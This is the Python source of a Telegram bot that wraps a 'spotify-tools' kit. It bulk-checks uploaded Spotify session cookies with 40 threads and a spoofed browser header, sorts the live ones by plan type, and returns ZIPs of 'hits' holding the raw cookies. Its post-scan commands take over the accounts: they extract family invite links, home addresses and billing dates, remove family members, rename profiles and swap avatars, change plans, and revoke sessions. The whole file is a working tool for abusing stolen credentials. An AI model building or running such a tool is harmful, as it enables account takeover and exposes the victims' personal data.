#!/usr/bin/env python3
"""
Spotify Tools Telegram Bot (Render-ready)
-----------------------------------------
Wraps sumitvoid/spotify-tools (/check, /link-gen, /remove, /clean, /upgrade, /dead)
for Telegram with .txt / .zip / .rar support, live progress updates, active-cookie
ZIP export, and post-scan action commands.
"""

import asyncio
import html
import io
import json
import logging
import os
import re
import shutil
import subprocess
import tempfile
import threading
import time
import urllib.request
import zipfile
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from typing import Any, Dict, List, Optional, Set, Tuple

import requests
from requests.adapters import HTTPAdapter

from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
    Update,
)
from telegram.constants import ParseMode
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# Import spotify-tools modules from ./scripts
_BASE_DIR = os.path.dirname(os.path.abspath(__file__))
_SCRIPTS_DIR = os.path.join(_BASE_DIR, "scripts")
import sys

if _SCRIPTS_DIR not in sys.path:
    sys.path.insert(0, _SCRIPTS_DIR)

from core import (  # noqa: E402
    DEFAULT_AVATAR,
    DEFAULT_DISPLAY_NAME,
    FAMILY_KEYWORDS,
    STUDENT_KEYWORDS,
    create_spotify_session,
    dedupe_accounts_by_sp_dc,
    extract_next_data_from_html,
    parse_accounts_from_file,
)
from link_gen import generate_link_for_manager  # noqa: E402
from remove import inspect_manager_hub, remove_member_robust  # noqa: E402
from clean import clean_single_account, resolve_avatar_path  # noqa: E402
from dead import kill_single_session  # noqa: E402
from upgrade import check_single_upgrade_account, implant_single_upgrade  # noqa: E402

logging.basicConfig(
    format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger("spotify-tools-bot")

MAX_FILE_BYTES = 25 * 1024 * 1024  # 25 MB
CHECK_WORKERS = int(os.environ.get("CHECK_WORKERS", "40"))

_thread_local = threading.local()


def _get_worker_session(cookies: Dict[str, Any]) -> requests.Session:
    """Reuse a keep-alive requests.Session per worker thread to avoid repeated TLS handshakes."""
    sess: Optional[requests.Session] = getattr(_thread_local, "session", None)
    if sess is None:
        sess = requests.Session()
        adapter = HTTPAdapter(pool_connections=8, pool_maxsize=8)
        sess.mount("https://", adapter)
        sess.mount("http://", adapter)
        sess.headers.update({
            "User-Agent": (
                "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                "AppleWebKit/537.36 (KHTML, like Gecko) "
                "Chrome/124.0.0.0 Safari/537.36"
            ),
            "Accept-Language": "en-US,en;q=0.9",
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
        })
        _thread_local.session = sess

    sess.cookies.clear()
    for k, v in cookies.items():
        if not k:
            continue
        sess.cookies.set(k, str(v), domain=".spotify.com")
        sess.cookies.set(k, str(v), domain="spotify.com")
    return sess


def fast_check_single_account(account_idx: int, total_accounts: int, account_data: Dict[str, Any]) -> Dict[str, Any]:
    """High-speed Spotify account check reusing per-thread TLS sessions and fast redirect short-circuit."""
    cookies = account_data["cookies"]
    raw_text = account_data["raw"]
    session = _get_worker_session(cookies)

    result: Dict[str, Any] = {
        "index": account_idx,
        "total": total_accounts,
        "status": "UNKNOWN",
        "source_file": account_data.get("source_file", "unknown"),
        "email": "Unknown",
        "country": "Unknown",
        "plan_name": "N/A",
        "role": "Unknown",
        "members_count": 0,
        "capacity": 6,
        "available_slots": 0,
        "raw": raw_text,
    }

    em = re.search(r"^(?:#\s*)?Email\s*:\s*([^\r\n]+)", raw_text, re.IGNORECASE | re.MULTILINE)
    if em:
        result["email"] = em.group(1).strip()
    cm = re.search(r"^Country\s*:\s*([^\r\n]+)", raw_text, re.MULTILINE)
    if cm:
        result["country"] = cm.group(1).strip()

    overview_url = "https://www.spotify.com/account/overview/"
    try:
        resp = session.get(overview_url, allow_redirects=False, timeout=7)
        if resp.status_code in (301, 302, 303, 307, 308):
            loc = resp.headers.get("Location", "")
            if "login" in loc.lower():
                result["status"] = "EXPIRED"
                result["role"] = "Session expired"
                return result
            resp = session.get(overview_url, allow_redirects=True, timeout=7)
    except Exception as exc:
        result["status"] = "EXPIRED"
        result["role"] = f"Request error: {exc}"
        return result

    if "login" in resp.url or resp.status_code != 200:
        result["status"] = "EXPIRED"
        result["role"] = "Session expired"
        return result

    if result["email"] == "Unknown" or result["country"] == "Unknown":
        try:
            resp_prof = session.get("https://www.spotify.com/api/account-settings/v1/profile", timeout=5)
            if resp_prof.status_code == 200:
                pdata = resp_prof.json().get("profile", {})
                if pdata.get("email"):
                    result["email"] = pdata.get("email")
                if pdata.get("country"):
                    result["country"] = str(pdata.get("country")).upper()
        except Exception:
            pass

    plan_card = None
    shortcuts: List[Dict[str, Any]] = []
    next_data = extract_next_data_from_html(resp.text)
    if next_data:
        try:
            pdata = next_data.get("props", {}).get("pageProps", {})
            widgets = pdata.get("dynamicWidgets", {})
            cards = widgets.get("PlanCard", [])
            shortcuts = widgets.get("Shortcut", [])
            if cards:
                plan_card = cards[0].get("props", {})
        except Exception:
            pass

    if not plan_card:
        result["status"] = "EXPIRED"
        result["role"] = "No subscription card found"
        return result

    result["plan_name"] = plan_card.get("planName") or "Premium"
    desc = plan_card.get("description") or ""
    sub_desc = plan_card.get("subDescription") or ""
    facepile = plan_card.get("facePile") or {}
    members = facepile.get("members") or []
    cap = int(facepile.get("maxCapacity", 6) or 6)

    result["members_count"] = len(members)
    result["capacity"] = cap
    result["available_slots"] = max(0, cap - len(members))

    plan_lower = result["plan_name"].lower()
    if "free" in plan_lower:
        result["status"] = "FREE"
        result["role"] = "Spotify Free"
        return result

    if any(k in plan_lower for k in STUDENT_KEYWORDS):
        result["status"] = "STUDENT"
        result["role"] = "Premium Student"
        return result

    if any(k in plan_lower for k in FAMILY_KEYWORDS):
        desc_lower = desc.lower()
        has_member_kw = any(k in desc_lower for k in ["member", "üye", "miembro", "membre", "mitglied"])
        if has_member_kw:
            is_mgr = False
        elif (
            "manager" in desc_lower
            or "yöneticisisin" in desc_lower
            or "gestor" in desc_lower
            or bool(sub_desc)
            or any("card" in s.get("id", "").lower() or "payment" in s.get("id", "").lower() for s in shortcuts)
            or any(k in desc_lower for k in ["next bill", "bill is", "rechnung", "fatura", "cobro", "prochain"])
        ):
            is_mgr = True
        else:
            is_mgr = False

        if is_mgr:
            result["status"] = "MANAGER"
            result["role"] = "Family Plan Manager (Admin)"
        else:
            result["status"] = "INVITED"
            result["role"] = "Invited Family Member"
        return result

    result["status"] = "INDIVIDUAL"
    result["role"] = result["plan_name"]
    return result

ACTIVE_STATUSES = ("MANAGER", "INVITED", "INDIVIDUAL", "STUDENT", "FREE")
PREMIUM_STATUSES = ("MANAGER", "INVITED", "INDIVIDUAL", "STUDENT")


def parse_allowed_users() -> Set[int]:
    raw = os.environ.get("ALLOWED_USERS", "").strip()
    if not raw:
        return set()
    allowed: Set[int] = set()
    for part in raw.split(","):
        part = part.strip()
        if part.lstrip("-").isdigit():
            allowed.add(int(part))
    return allowed


ALLOWED_USERS = parse_allowed_users()


def is_authorized(update: Update) -> bool:
    if not ALLOWED_USERS:
        return True
    user = update.effective_user
    return user is not None and user.id in ALLOWED_USERS


# =====================================================================
# RENDER HTTP HEALTH-CHECK SERVER & KEEP-ALIVE
# =====================================================================
class HealthHandler(BaseHTTPRequestHandler):
    def _send_ok(self, include_body: bool = True) -> None:
        body = json.dumps(
            {"status": "ok", "service": "spotify-tools-tg-bot"}
        ).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        if include_body:
            self.wfile.write(body)

    def do_GET(self) -> None:
        if self.path in ("/", "/health", "/healthz"):
            self._send_ok(include_body=True)
        else:
            self.send_response(404)
            self.end_headers()

    def do_HEAD(self) -> None:
        if self.path in ("/", "/health", "/healthz"):
            self._send_ok(include_body=False)
        else:
            self.send_response(404)
            self.end_headers()

    def log_message(self, format: str, *args: Any) -> None:
        return


def start_health_server(port: int) -> ThreadingHTTPServer:
    server = ThreadingHTTPServer(("0.0.0.0", port), HealthHandler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    logger.info("Health-check HTTP server listening on 0.0.0.0:%d", port)
    return server


def start_keep_alive() -> None:
    base_url = os.environ.get("RENDER_EXTERNAL_URL", "").strip().rstrip("/")
    if not base_url:
        return
    interval = int(os.environ.get("KEEP_ALIVE_INTERVAL", "600"))
    health_url = f"{base_url}/health"

    def _ping_loop() -> None:
        while True:
            time.sleep(interval)
            try:
                req = urllib.request.Request(health_url, method="GET")
                with urllib.request.urlopen(req, timeout=10) as resp:
                    logger.debug("Keep-alive ping %s -> %d", health_url, resp.status)
            except Exception as exc:
                logger.warning("Keep-alive ping failed: %s", exc)

    threading.Thread(target=_ping_loop, daemon=True).start()
    logger.info("Keep-alive pinger enabled for %s every %ds", health_url, interval)


# =====================================================================
# ARCHIVE EXTRACTION (.txt / .zip / .rar)
# =====================================================================
def extract_rar_to_dir(rar_path: str, out_dir: str) -> None:
    """Extract a .rar archive using unrar, 7z, or bsdtar."""
    if shutil.which("unrar"):
        res = subprocess.run(
            ["unrar", "x", "-o+", "-y", rar_path, out_dir],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=60,
        )
        if res.returncode == 0:
            return
    if shutil.which("7z"):
        res = subprocess.run(
            ["7z", "x", "-y", f"-o{out_dir}", rar_path],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=60,
        )
        if res.returncode == 0:
            return
    if shutil.which("bsdtar"):
        res = subprocess.run(
            ["bsdtar", "-xf", rar_path, "-C", out_dir],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            timeout=60,
        )
        if res.returncode == 0:
            return
    raise RuntimeError("No working RAR extractor (unrar / 7z / bsdtar) found on server.")


def load_accounts_from_upload(filename: str, raw_bytes: bytes) -> List[Dict[str, Any]]:
    """Load and deduplicate Spotify cookie accounts from .txt, .zip, or .rar."""
    lower = filename.lower()
    accounts: List[Dict[str, Any]] = []

    with tempfile.TemporaryDirectory() as tmpdir:
        if lower.endswith(".txt"):
            fpath = os.path.join(tmpdir, os.path.basename(filename))
            with open(fpath, "wb") as f:
                f.write(raw_bytes)
            for acc in parse_accounts_from_file(fpath):
                acc["source_file"] = os.path.basename(filename)
                accounts.append(acc)
        elif lower.endswith(".zip"):
            zpath = os.path.join(tmpdir, "upload.zip")
            with open(zpath, "wb") as f:
                f.write(raw_bytes)
            extract_dir = os.path.join(tmpdir, "extracted")
            os.makedirs(extract_dir, exist_ok=True)
            with zipfile.ZipFile(zpath, "r") as zf:
                for member in zf.infolist():
                    if member.is_dir():
                        continue
                    base = os.path.basename(member.filename)
                    if not base or base.startswith(".") or "__MACOSX" in member.filename:
                        continue
                    if not base.lower().endswith(".txt"):
                        continue
                    target = os.path.join(extract_dir, f"{len(accounts)}_{base}")
                    with open(target, "wb") as out_f:
                        out_f.write(zf.read(member.filename))
                    for acc in parse_accounts_from_file(target):
                        acc["source_file"] = base
                        accounts.append(acc)
        elif lower.endswith(".rar"):
            rpath = os.path.join(tmpdir, "upload.rar")
            with open(rpath, "wb") as f:
                f.write(raw_bytes)
            extract_dir = os.path.join(tmpdir, "extracted")
            os.makedirs(extract_dir, exist_ok=True)
            extract_rar_to_dir(rpath, extract_dir)
            for root, _dirs, files in os.walk(extract_dir):
                for fname in sorted(files):
                    if not fname.lower().endswith(".txt") or fname.startswith("."):
                        continue
                    full = os.path.join(root, fname)
                    for acc in parse_accounts_from_file(full):
                        acc["source_file"] = fname
                        accounts.append(acc)

    return dedupe_accounts_by_sp_dc(accounts)


# =====================================================================
# LIVE SCANNING & SUMMARY FORMATTING
# =====================================================================
def format_live_progress(
    done: int,
    total: int,
    speed: float,
    counts: Dict[str, int],
) -> str:
    active = sum(counts.get(s, 0) for s in ACTIVE_STATUSES)
    premium = sum(counts.get(s, 0) for s in PREMIUM_STATUSES)
    free_cnt = counts.get("FREE", 0)
    dead_cnt = counts.get("EXPIRED", 0)

    return (
        f"🛡️ <b>SPOTIFY BULK CHECKER</b> 🛡️\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏳ <b>Progress:</b> {done}/{total} ({speed:.1f} acc/s)\n"
        f"✅ <b>Active:</b> {active}\n"
        f"  ├─ 👑 <b>Manager:</b> {counts.get('MANAGER', 0)}\n"
        f"  ├─ 🎟️ <b>Invited:</b> {counts.get('INVITED', 0)}\n"
        f"  ├─ 👤 <b>Individual:</b> {counts.get('INDIVIDUAL', 0)}\n"
        f"  ├─ 🎓 <b>Student:</b> {counts.get('STUDENT', 0)}\n"
        f"  └─ 🆓 <b>Free:</b> {free_cnt}\n"
        f"👑 <b>Premium:</b> {premium}\n"
        f"🆓 <b>Free:</b> {free_cnt}\n"
        f"❌ <b>Dead / Expired:</b> {dead_cnt}\n"
        f"━━━━━━━━━━━━━━━━━━━━━"
    )


def format_final_summary(
    filename: str,
    total: int,
    elapsed: float,
    counts: Dict[str, int],
) -> str:
    speed = (total / elapsed) if elapsed > 0 else 0.0
    active = sum(counts.get(s, 0) for s in ACTIVE_STATUSES)
    premium = sum(counts.get(s, 0) for s in PREMIUM_STATUSES)
    free_cnt = counts.get("FREE", 0)
    dead_cnt = counts.get("EXPIRED", 0)

    return (
        f"🛡️ <b>SPOTIFY SCAN COMPLETE</b> 🛡️\n"
        f"━━━━━━━━━━━━━━━━━━━━━\n"
        f"📄 <b>File:</b> <code>{html.escape(filename)}</code>\n"
        f"📦 <b>Checked:</b> {total} ({speed:.1f} acc/s)\n"
        f"✅ <b>Active:</b> {active}\n"
        f"  ├─ 👑 <b>Manager:</b> {counts.get('MANAGER', 0)}\n"
        f"  ├─ 🎟️ <b>Invited:</b> {counts.get('INVITED', 0)}\n"
        f"  ├─ 👤 <b>Individual:</b> {counts.get('INDIVIDUAL', 0)}\n"
        f"  ├─ 🎓 <b>Student:</b> {counts.get('STUDENT', 0)}\n"
        f"  └─ 🆓 <b>Free:</b> {free_cnt}\n"
        f"👑 <b>Premium:</b> {premium}\n"
        f"🆓 <b>Free:</b> {free_cnt}\n"
        f"❌ <b>Dead / Expired:</b> {dead_cnt}\n"
        f"━━━━━━━━━━━━━━━━━━━━━"
    )


def format_hit_entry(res: Dict[str, Any]) -> str:
    return (
        f"✅ SPOTIFY HIT\n"
        f"File: {res['source_file']}\n"
        f"Email: {res['email']}\n"
        f"Country: {res['country']}\n"
        f"Plan: {res['plan_name']}\n"
        f"Role: {res['role']}\n"
        f"{res['raw']}\n"
        f"========================================\n\n"
    )


def build_active_zip(results: List[Dict[str, Any]]) -> Optional[bytes]:
    """Build an in-memory ZIP containing all active cookies split by branch."""
    buckets: Dict[str, List[str]] = {
        "manager.txt": [],
        "invited.txt": [],
        "individual.txt": [],
        "student.txt": [],
        "free.txt": [],
    }
    status_to_file = {
        "MANAGER": "manager.txt",
        "INVITED": "invited.txt",
        "INDIVIDUAL": "individual.txt",
        "STUDENT": "student.txt",
        "FREE": "free.txt",
    }

    for res in results:
        fname = status_to_file.get(res.get("status", ""))
        if fname:
            buckets[fname].append(format_hit_entry(res))

    if not any(buckets.values()):
        return None

    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        for fname, entries in buckets.items():
            if entries:
                zf.writestr(fname, "".join(entries).encode("utf-8"))
    return buf.getvalue()


ACTIONS_KEYBOARD = InlineKeyboardMarkup(
    [
        [
            InlineKeyboardButton("🔗 /linkgen (Invite Links)", callback_data="act:linkgen"),
            InlineKeyboardButton("🧹 /remove (Clean Family)", callback_data="act:remove"),
        ],
        [
            InlineKeyboardButton("✨ /clean (Name & Avatar)", callback_data="act:clean"),
            InlineKeyboardButton("⬆️ /upgrade (To Family)", callback_data="act:upgrade"),
        ],
        [
            InlineKeyboardButton("💀 /dead (Kill Sessions)", callback_data="act:dead"),
        ],
    ]
)

ACTIONS_TEXT = (
    "⚡ <b>Choose an action to perform on your scanned cookies:</b>\n\n"
    "• /linkgen — Generate Family invite links, address &amp; billing (from <b>Manager</b>)\n"
    "• /remove — Remove non-owner members (from <b>Manager</b>)\n"
    "• /clean — Update display name &amp; profile picture (on <b>Active</b>)\n"
    "• /upgrade — Check &amp; upgrade <b>Individual</b> accounts to Family\n"
    "• /dead — Kill / revoke active Spotify cookie sessions"
)


# =====================================================================
# TELEGRAM HANDLERS
# =====================================================================
async def cmd_start(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return

    user = update.effective_user
    first_name = html.escape(user.first_name) if user and user.first_name else "there"

    text = (
        f"🎧 <b>Welcome to Spotify Tools Bot, {first_name}!</b>\n\n"
        f"Send your Spotify cookies as a <b>.txt</b>, <b>.zip</b>, or <b>.rar</b> file to start bulk checking.\n\n"
        f"<b>What you get:</b>\n"
        f"• ⚡ Live bulk checking speed &amp; progress\n"
        f"• 📊 Breakdown by <b>Manager</b>, <b>Invited</b>, <b>Individual</b>, <b>Student</b>, and <b>Free</b>\n"
        f"• 📦 Downloadable <code>.zip</code> with all active cookies\n"
        f"• 🛠️ Post-scan commands: /linkgen, /remove, /clean, /upgrade, /dead"
    )
    await update.effective_message.reply_text(
        text,
        parse_mode=ParseMode.HTML,
        reply_markup=ReplyKeyboardRemove(),
    )


async def cmd_help(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return
    await update.effective_message.reply_text(
        "📤 Upload a <code>.txt</code>, <code>.zip</code>, or <code>.rar</code> file containing Spotify cookies.\n\n"
        + ACTIONS_TEXT,
        parse_mode=ParseMode.HTML,
    )


async def cmd_ping(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return
    await update.effective_message.reply_text("🏓 Pong! Spotify Tools Bot is online.")


async def handle_document(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return

    message = update.effective_message
    doc = message.document
    if doc is None:
        return

    filename = doc.file_name or "cookies.txt"
    lower_name = filename.lower()

    if doc.file_size and doc.file_size > MAX_FILE_BYTES:
        await message.reply_text("❌ File is too large (max 25 MB).")
        return

    if not lower_name.endswith((".txt", ".zip", ".rar")):
        await message.reply_text(
            "⚠️ Unsupported file format. Please send a <code>.txt</code>, <code>.zip</code>, or <code>.rar</code> file.",
            parse_mode=ParseMode.HTML,
        )
        return

    progress_msg = await message.reply_text("📥 Downloading file...")

    tg_file = await doc.get_file()
    buf = io.BytesIO()
    await tg_file.download_to_memory(out=buf)
    raw_bytes = buf.getvalue()

    try:
        accounts = await asyncio.to_thread(load_accounts_from_upload, filename, raw_bytes)
    except Exception as exc:
        await progress_msg.edit_text(f"❌ Failed to read archive: <code>{html.escape(str(exc))}</code>", parse_mode=ParseMode.HTML)
        return

    total = len(accounts)
    if total == 0:
        await progress_msg.edit_text("⚠️ No valid Spotify cookie accounts found in that file.")
        return

    counts: Dict[str, int] = {
        "MANAGER": 0,
        "INVITED": 0,
        "INDIVIDUAL": 0,
        "STUDENT": 0,
        "FREE": 0,
        "EXPIRED": 0,
    }
    results: List[Dict[str, Any]] = []
    done = 0
    lock = threading.Lock()
    start_ts = time.monotonic()

    def _run_batch() -> None:
        nonlocal done
        with ThreadPoolExecutor(max_workers=CHECK_WORKERS) as executor:
            futures = [
                executor.submit(fast_check_single_account, idx, total, acc)
                for idx, acc in enumerate(accounts, 1)
            ]
            for fut in as_completed(futures):
                res = fut.result()
                st = res.get("status", "EXPIRED")
                if st not in counts:
                    st = "EXPIRED"
                with lock:
                    results.append(res)
                    counts[st] += 1
                    done += 1

    scan_task = asyncio.create_task(asyncio.to_thread(_run_batch))

    while not scan_task.done():
        with lock:
            snap_done = done
            snap_counts = dict(counts)
        elapsed = max(0.01, time.monotonic() - start_ts)
        speed = snap_done / elapsed
        try:
            await progress_msg.edit_text(
                format_live_progress(snap_done, total, speed, snap_counts),
                parse_mode=ParseMode.HTML,
            )
        except Exception:
            pass
        try:
            await asyncio.wait_for(asyncio.shield(scan_task), timeout=1.5)
        except asyncio.TimeoutError:
            continue

    await scan_task
    total_elapsed = max(0.01, time.monotonic() - start_ts)

    # Save active results into user_data for post-scan actions
    active_results = [r for r in results if r.get("status") in ACTIVE_STATUSES]
    context.user_data["last_scan"] = {
        "filename": filename,
        "results": active_results,
        "accounts": [
            {
                "cookies": next(
                    (a["cookies"] for a in accounts if a.get("raw") == r.get("raw")),
                    {},
                ),
                "raw": r.get("raw", ""),
                "source_file": r.get("source_file", filename),
                "status": r.get("status"),
                "email": r.get("email"),
                "country": r.get("country"),
            }
            for r in active_results
        ],
    }

    # Delete progress message
    try:
        await progress_msg.delete()
    except Exception:
        pass

    summary_caption = format_final_summary(filename, total, total_elapsed, counts)
    zip_bytes = build_active_zip(results)

    if zip_bytes:
        zip_io = io.BytesIO(zip_bytes)
        base_stem = os.path.splitext(os.path.basename(filename))[0]
        zip_io.name = f"active_{base_stem}.zip"
        await message.reply_document(
            document=zip_io,
            caption=summary_caption,
            parse_mode=ParseMode.HTML,
        )
    else:
        await message.reply_text(
            summary_caption + "\n\n<i>No active cookies found.</i>",
            parse_mode=ParseMode.HTML,
        )

    if active_results:
        await message.reply_text(
            ACTIONS_TEXT,
            parse_mode=ParseMode.HTML,
            reply_markup=ACTIONS_KEYBOARD,
        )


# =====================================================================
# POST-SCAN ACTIONS (/linkgen, /remove, /clean, /upgrade, /dead)
# =====================================================================
def _get_last_scan_accounts(context: ContextTypes.DEFAULT_TYPE) -> List[Dict[str, Any]]:
    data = context.user_data.get("last_scan") or {}
    return data.get("accounts") or []


async def _run_action(
    action: str,
    target_msg: Any,
    context: ContextTypes.DEFAULT_TYPE,
) -> None:
    accounts = _get_last_scan_accounts(context)
    if not accounts:
        await target_msg.reply_text(
            "⚠️ No active scanned cookies in session yet. Send a <code>.txt</code>, <code>.zip</code>, or <code>.rar</code> file first.",
            parse_mode=ParseMode.HTML,
        )
        return

    status_msg = await target_msg.reply_text(f"⏳ Running <b>/{action}</b>...", parse_mode=ParseMode.HTML)

    if action == "linkgen":
        managers = [a for a in accounts if a.get("status") == "MANAGER" and a.get("cookies")]
        if not managers:
            await status_msg.edit_text("⚠️ No <b>Manager</b> accounts found in the last scan.", parse_mode=ParseMode.HTML)
            return

        def _do_linkgen() -> Tuple[str, List[Dict[str, Any]]]:
            out_txt: List[str] = []
            out_json: List[Dict[str, Any]] = []
            for idx, acc in enumerate(managers, 1):
                res = generate_link_for_manager(idx, len(managers), acc)
                out_json.append(res)
                if res.get("status") == "SUCCESS":
                    out_txt.append(
                        f"Email: {res.get('email')}\n"
                        f"Invite Link: {res.get('invite_link')}\n"
                        f"Address: {res.get('address')}\n"
                        f"Free Slots: {res.get('free_slots')}/{res.get('capacity')}\n"
                        f"Next Bill: {res.get('next_bill_date')} ({res.get('next_bill_amount')})\n"
                        + "=" * 45 + "\n"
                    )
            return "\n".join(out_txt), out_json

        txt_data, json_data = await asyncio.to_thread(_do_linkgen)
        ok_count = sum(1 for r in json_data if r.get("status") == "SUCCESS")
        await status_msg.edit_text(
            f"🔗 <b>Link Gen Complete</b>\nManagers: {len(managers)} | Generated: {ok_count}",
            parse_mode=ParseMode.HTML,
        )
        if txt_data:
            bio = io.BytesIO(txt_data.encode("utf-8"))
            bio.name = "links.txt"
            await target_msg.reply_document(document=bio, caption=f"🔗 {ok_count} Family invite link(s)")
        return

    if action == "remove":
        managers = [a for a in accounts if a.get("status") == "MANAGER" and a.get("cookies")]
        if not managers:
            await status_msg.edit_text("⚠️ No <b>Manager</b> accounts found in the last scan.", parse_mode=ParseMode.HTML)
            return

        def _do_remove() -> Tuple[int, int]:
            cleaned_accs = 0
            removed_members = 0
            for acc in managers:
                sess = create_spotify_session(acc["cookies"])
                hub = inspect_manager_hub(sess)
                if hub.get("status") != "SUCCESS":
                    continue
                csrf = hub["csrf_token"]
                hub_url = hub["hub_url"]
                rem = hub.get("removable_members") or []
                if rem:
                    cleaned_accs += 1
                for m in rem:
                    ok, csrf = remove_member_robust(sess, csrf, hub_url, m["id"])
                    if ok:
                        removed_members += 1
            return cleaned_accs, removed_members

        cleaned_accs, removed_members = await asyncio.to_thread(_do_remove)
        await status_msg.edit_text(
            f"🧹 <b>Family Clean Complete</b>\n"
            f"Managers checked: {len(managers)}\n"
            f"Accounts with members removed: {cleaned_accs}\n"
            f"Total members removed: {removed_members}",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "clean":
        def _do_clean() -> Tuple[int, int]:
            ok_cnt = 0
            fail_cnt = 0
            avatar = resolve_avatar_path(DEFAULT_AVATAR)
            with tempfile.TemporaryDirectory() as tmp_res:
                for idx, acc in enumerate(accounts, 1):
                    entry = {
                        "file_path": acc.get("source_file", "cookie.txt"),
                        "account_idx": idx,
                        "cookies": acc["cookies"],
                        "raw": acc.get("raw", ""),
                    }
                    res = clean_single_account(
                        idx,
                        len(accounts),
                        entry,
                        target_name=DEFAULT_DISPLAY_NAME,
                        avatar_path=avatar,
                        dry_run=False,
                        results_dir=tmp_res,
                    )
                    if res.get("alive") and (res.get("name_updated") or res.get("avatar_updated")):
                        ok_cnt += 1
                    else:
                        fail_cnt += 1
            return ok_cnt, fail_cnt

        ok_cnt, fail_cnt = await asyncio.to_thread(_do_clean)
        await status_msg.edit_text(
            f"✨ <b>Profile Clean Complete</b>\n"
            f"Updated: {ok_cnt} | Skipped/Failed: {fail_cnt}",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "upgrade":
        individuals = [a for a in accounts if a.get("status") == "INDIVIDUAL" and a.get("cookies")]
        if not individuals:
            await status_msg.edit_text("⚠️ No <b>Individual</b> accounts found in the last scan.", parse_mode=ParseMode.HTML)
            return

        def _do_upgrade() -> Tuple[int, int]:
            eligible = 0
            upgraded = 0
            with tempfile.TemporaryDirectory() as tmp_res:
                for idx, acc in enumerate(individuals, 1):
                    res = check_single_upgrade_account(idx, len(individuals), acc, dry_run=False)
                    if res.get("eligible"):
                        eligible += 1
                        imp = implant_single_upgrade(res, dry_run=False, results_dir=tmp_res)
                        if imp.get("upgraded"):
                            upgraded += 1
            return eligible, upgraded

        eligible, upgraded = await asyncio.to_thread(_do_upgrade)
        await status_msg.edit_text(
            f"⬆️ <b>Upgrade Complete</b>\n"
            f"Individual checked: {len(individuals)}\n"
            f"Eligible: {eligible} | Upgraded: {upgraded}",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "dead":
        def _do_dead() -> Tuple[int, int]:
            killed = 0
            failed = 0
            for acc in accounts:
                ok, _reason = kill_single_session(acc["cookies"])
                if ok:
                    killed += 1
                else:
                    failed += 1
            return killed, failed

        killed, failed = await asyncio.to_thread(_do_dead)
        await status_msg.edit_text(
            f"💀 <b>Session Kill Complete</b>\n"
            f"Revoked: {killed} | Failed: {failed}",
            parse_mode=ParseMode.HTML,
        )


async def cmd_action(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return
    cmd = (update.effective_message.text or "").lstrip("/").split()[0].lower()
    await _run_action(cmd, update.effective_message, context)


async def handle_action_callback(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    query = update.callback_query
    if not query:
        return
    await query.answer()
    if not is_authorized(update):
        await query.message.reply_text("⛔ You are not authorized to use this bot.")
        return
    data = query.data or ""
    if data.startswith("act:"):
        action = data.split(":", 1)[1]
        await _run_action(action, query.message, context)


async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE) -> None:
    if not is_authorized(update):
        await update.effective_message.reply_text("⛔ You are not authorized to use this bot.")
        return
    await update.effective_message.reply_text(
        "📤 Please send your Spotify cookies as a <b>.txt</b>, <b>.zip</b>, or <b>.rar</b> file.",
        parse_mode=ParseMode.HTML,
    )


def main() -> None:
    token = os.environ.get("BOT_TOKEN", "").strip()
    if not token:
        logger.error("BOT_TOKEN environment variable is not set!")
        raise SystemExit(1)

    port = int(os.environ.get("PORT", "10000"))
    start_health_server(port)
    start_keep_alive()

    app = Application.builder().token(token).build()
    app.add_handler(CommandHandler("start", cmd_start))
    app.add_handler(CommandHandler("help", cmd_help))
    app.add_handler(CommandHandler("ping", cmd_ping))
    for cmd_name in ("linkgen", "remove", "clean", "upgrade", "dead"):
        app.add_handler(CommandHandler(cmd_name, cmd_action))
    app.add_handler(CallbackQueryHandler(handle_action_callback, pattern=r"^act:"))
    app.add_handler(MessageHandler(filters.Document.ALL, handle_document))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND, handle_text))

    logger.info("Starting Spotify Tools Telegram bot in polling mode...")
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
